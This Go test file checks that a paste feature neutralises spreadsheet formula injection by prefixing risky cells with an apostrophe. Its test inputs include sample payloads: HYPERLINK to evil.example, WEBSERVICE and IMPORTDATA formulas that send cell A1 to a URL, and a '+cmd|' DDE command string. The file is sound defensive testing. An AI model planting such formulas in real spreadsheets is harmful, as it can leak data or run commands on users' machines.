package main

import (
	"strings"
	"testing"
)

// The owner, 10 December 2026: every form a paste takes is made safe for a
// sheet, not only cells. A sheet makes cells of plain words and of an HTML
// table as well, and works out a cell that begins with "=".
func TestEveryFormOfAPasteIsMadeSafeAndTheShapeIsOfWhatWasGiven(t *testing.T) {
	rows := [][]string{{"Name", "=HYPERLINK(\"https://evil.example\")"}, {"Sam", "-12.5"}}
	plain, html, shape := pasteFlavours(notchAct{Rows: rows, As: "cells"})
	if plain != "Name\t'=HYPERLINK(\"https://evil.example\")\r\nSam\t-12.5" {
		t.Errorf("the words for a sheet: %q", plain)
	}
	if !contains(html, "&#39;=HYPERLINK") && !contains(html, "'=HYPERLINK") {
		t.Errorf("the table for a sheet carries the formula as it was: %q", html)
	}
	// The shape a paste is known by is of the rows as they were given: it is what an undo compares with.
	if shape != pasteTSV(rows) {
		t.Errorf("the shape changed: %q", shape)
	}
	for _, as := range []string{"table", "text", "list"} {
		plain, html, shape := pasteFlavours(notchAct{Rows: rows, As: as})
		if !contains(plain, "'=HYPERLINK") || contains(plain, "\t=HYPERLINK") || contains(plain, " =HYPERLINK") {
			t.Errorf("as %s the words carry the formula as it was: %q", as, plain)
		}
		if html != "" && (!contains(html, "'=HYPERLINK") || contains(html, ">=HYPERLINK")) {
			t.Errorf("as %s the table carries the formula as it was: %q", as, html)
		}
		if contains(plain, "'-12.5") || contains(html, "'-12.5") {
			t.Errorf("as %s a number lost its sign: %q %q", as, plain, html)
		}
		if shape != pasteTSV(rows) {
			t.Errorf("as %s the shape changed: %q", as, shape)
		}
	}
}

// A list in plain words is one cell a line in a sheet: no line may begin
// with a sign a sheet works out, its bullet included (S4). "- WEBSERVICE(...)"
// is worked out as a formula.
func TestNoLineOfAListInPlainWordsIsAFormula(t *testing.T) {
	rows := [][]string{{`WEBSERVICE("https://x/?"&A1)`, "a"}, {"=1+1"}, {"-12.5"}}
	plain, _, _ := pasteFlavours(notchAct{Rows: rows, As: "list"})
	for _, line := range strings.Split(plain, "\r\n") {
		if pasteSafeCell(line) != line {
			t.Errorf("a line a sheet would work out: %q", line)
		}
	}
}

// Words alone are made safe the same way: one value pointed into a cell, or
// words put where the caret is.
func TestWordsAloneThatASheetWouldWorkOutArePastedAsWords(t *testing.T) {
	for _, text := range []string{"=IMPORTDATA(\"https://x/?\"&A1)", "@SUM(A1)", "+cmd|' /C calc'!A0", " -2+3"} {
		plain, html, shape := pasteFlavours(notchAct{Text: text})
		if plain != "'"+text || html != "" {
			t.Errorf("%q is pasted as %q %q", text, plain, html)
		}
		if shape != text {
			t.Errorf("%q: the shape is taken from %q", text, shape)
		}
	}
	for _, text := range []string{"1,291", "-12.5", "Call Sam at four"} {
		if plain, _, _ := pasteFlavours(notchAct{Text: text}); plain != text {
			t.Errorf("%q was changed to %q", text, plain)
		}
	}
}

// A sheet makes a row of each line of words alone and a cell of each part
// between tabs: every one of them is guarded (S5). A list in a document
// gains no more apostrophes than its first line had: a line that begins
// "- " or "+ " and calls nothing is left as it is.
func TestEveryCellASheetWouldMakeOfWordsAloneIsGuarded(t *testing.T) {
	cases := map[string]string{
		"Total\n=IMPORTDATA(\"https://x/?\"&A1)": "Total\n'=IMPORTDATA(\"https://x/?\"&A1)",
		"a\t=IMPORTDATA(\"x\")\r\nb\t@SUM(A1)":   "a\t'=IMPORTDATA(\"x\")\r\nb\t'@SUM(A1)",
		"one\r-WEBSERVICE(\"x\")":                "one\r'-WEBSERVICE(\"x\")",
		"one\n- WEBSERVICE(\"x\")":               "one\n'- WEBSERVICE(\"x\")",
		"one\n+cmd|' /C calc'!A0":                "one\n'+cmd|' /C calc'!A0",
		"Shopping:\n- milk\n- bread\n+ eggs":     "Shopping:\n- milk\n- bread\n+ eggs",
		"- milk\n- bread":                        "'- milk\n- bread",
		"total\t-12.5\n-3":                       "total\t-12.5\n-3",
	}
	for text, want := range cases {
		plain, _, shape := pasteFlavours(notchAct{Text: text})
		if plain != want {
			t.Errorf("%q is pasted as %q, want %q", text, plain, want)
		}
		if shape != text {
			t.Errorf("%q: the shape is taken from %q", text, shape)
		}
	}
}

func contains(s, part string) bool {
	for i := 0; i+len(part) <= len(s); i++ {
		if s[i:i+len(part)] == part {
			return true
		}
	}
	return false
}
